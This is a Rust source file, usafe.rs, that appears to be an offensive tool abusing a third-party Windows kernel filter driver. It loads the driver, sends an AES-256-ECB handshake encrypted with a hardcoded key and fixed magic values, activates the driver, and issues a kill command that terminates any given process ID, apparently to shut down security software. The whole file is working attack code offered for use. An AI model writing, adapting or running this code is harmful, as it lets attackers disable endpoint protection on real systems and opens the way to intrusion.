// src/usafe.rs
use crate::filterport::FilterPortClient;
use aes::Aes256;
use aes::cipher::{BlockCipherEncrypt, KeyInit};
use std::io;
use std::path::Path;
use windows::Win32::Foundation::S_OK;

const PORT_NAME: &str = "\\{39341D19-B97D-4969-ADCE-4C7E934FDF49}";
const AES_KEY: &[u8; 32] = b"UOv&NoA&C&OkWRh%Ezp4OgRX_ke$R4QH";

/// Encrypt data using AES-256 in ECB mode with PKCS#7 padding.
fn aes_encrypt(data: &[u8]) -> Vec<u8> {
    let cipher = Aes256::new(AES_KEY.into());

    let pos = data.len();
    let rem = 16 - (pos % 16);

    let mut buf = vec![0u8; pos + rem];
    buf[..pos].copy_from_slice(data);

    for byte in buf.iter_mut().skip(pos) {
        *byte = rem as u8;
    }

    let (blocks, remainder) = buf.as_chunks_mut::<16>();
    debug_assert!(remainder.is_empty());
    for block in blocks {
        cipher.encrypt_block(block.into());
    }

    buf
}

pub struct UsafeClient {
    inner: FilterPortClient,
}

impl UsafeClient {
    pub fn new(service_name: &str, driver_path: impl AsRef<Path>) -> io::Result<Self> {
        // create FilterPortClient, which will load the driver and connect to the port
        let inner = FilterPortClient::new(service_name, driver_path, "220000", PORT_NAME)?;

        //  Perform handshake and activate the driver
        if let Err(e) = Self::handshake_and_activate(&inner) {
            //  If handshake or activation fails, we should clean up the connection and return the error
            return Err(e);
        }

        Ok(Self { inner })
    }

    fn handshake_and_activate(client: &FilterPortClient) -> io::Result<()> {
        // ========== Handshake ==========
        let mut handshake = Vec::with_capacity(36);
        handshake.extend_from_slice(&0x55484C4Fu32.to_le_bytes()); // OLHU
        handshake.extend_from_slice(&0x55465345u32.to_le_bytes()); // ESFU
        handshake.extend_from_slice(&0x00000007u32.to_le_bytes());
        handshake.extend_from_slice(&0x0000000220260824u64.to_le_bytes());
        handshake.extend_from_slice(&0x0000006Fu32.to_le_bytes());
        handshake.extend_from_slice(&0xC29EEA01u32.to_le_bytes());
        handshake.extend_from_slice(&0x0000000000000000u64.to_le_bytes());

        let cipher = aes_encrypt(&handshake);
        let (status_hs, _) = client.send_raw_with_out_hresult(&cipher, 64);

        if status_hs != S_OK {
            return Err(io::Error::other(format!(
                "Handshake failed: 0x{:08X}",
                status_hs.0 as u32
            )));
        }
        println!("[+] Handshake success");

        // ========== Activate ==========
        let mut activate_cmd = [0u8; 16];
        activate_cmd[0..4].copy_from_slice(&0x7576u32.to_le_bytes());
        let cipher_act = aes_encrypt(&activate_cmd);

        let (status_act, _) = client.send_raw_with_out_hresult(&cipher_act, 64);

        if status_act != S_OK {
            return Err(io::Error::other(format!(
                "Activate failed: 0x{:08X}",
                status_act.0 as u32
            )));
        }
        println!("[+] Activate success");

        Ok(())
    }

    /// Terminate the specified process
    pub fn kill_process(&self, target_pid: u32) -> io::Result<()> {
        let mut kill_cmd = [0u8; 12];
        kill_cmd[0..4].copy_from_slice(&0x757Bu32.to_le_bytes());
        kill_cmd[4..8].copy_from_slice(&target_pid.to_le_bytes());
        kill_cmd[8..12].copy_from_slice(&0u32.to_le_bytes());

        let cipher = aes_encrypt(&kill_cmd);
        let (status, _) = self.inner.send_raw_with_out_hresult(&cipher, 64);

        if status == S_OK {
            println!("[+] Process {} terminated", target_pid);
            Ok(())
        } else {
            Err(io::Error::other(format!(
                "Kill command failed for PID {}: 0x{:08X}",
                target_pid, status.0 as u32
            )))
        }
    }
}